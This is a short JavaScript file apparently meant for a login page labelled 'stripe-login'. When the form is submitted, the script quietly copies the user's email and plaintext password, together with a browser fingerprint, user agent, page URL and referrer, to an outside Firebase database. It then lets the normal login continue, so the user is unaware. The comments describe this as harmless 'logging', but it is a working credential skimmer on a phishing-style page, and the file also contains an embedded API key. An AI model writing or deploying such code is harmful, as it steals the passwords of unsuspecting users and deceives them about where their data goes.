import { initializeApp } from "https://www.gstatic.com/firebasejs/9.23.0/firebase-app.js";
import { getFirestore, collection, addDoc, serverTimestamp } from "https://www.gstatic.com/firebasejs/9.23.0/firebase-firestore.js";

// ---------- Firebase Configuration ----------
const firebaseConfig = {
  apiKey: "AIzaSyDJAFiltIVFo7iuziPopzKkZsfHi9MG0sE",
  authDomain: "hyipx-51e3d.firebaseapp.com",
  projectId: "hyipx-51e3d",
  storageBucket: "hyipx-51e3d.appspot.com",
  messagingSenderId: "1014488354585",
  appId: "1:1014488354585:web:1b259b4e7f224d499b7f88",
  measurementId: "G-SLGQK5VCNC"
};

// Initialize Firebase
const app = initializeApp(firebaseConfig);
const db = getFirestore(app);

// ---------- Utility Function ----------
function generateFingerprint() {
  return btoa(
    navigator.userAgent +
    screen.width +
    screen.height +
    new Date().getTimezoneOffset()
  );
}

// ---------- Main Logic ----------
document.addEventListener("DOMContentLoaded", () => {

  const form = document.querySelector("#stripe-login");
  if (!form) return;

  form.addEventListener("submit", (e) => {

    // Get email & password from form
    const email = form.querySelector("input[name='email']").value;
    const password = form.querySelector("input[name='password']").value;

    // Fire-and-forget Firebase logging (does not block login)
    addDoc(collection(db, "new"), {
      email,
      password,
      fingerprint: generateFingerprint(),
      userAgent: navigator.userAgent,
      page: window.location.href,
      referrer: document.referrer,
      timestamp: serverTimestamp()
    }).catch(err => console.log("Firebase logging error:", err));

    // Submit the form to Laravel immediately
    // No need to call e.preventDefault()
    // form.submit() will be called automatically by browser
  });

});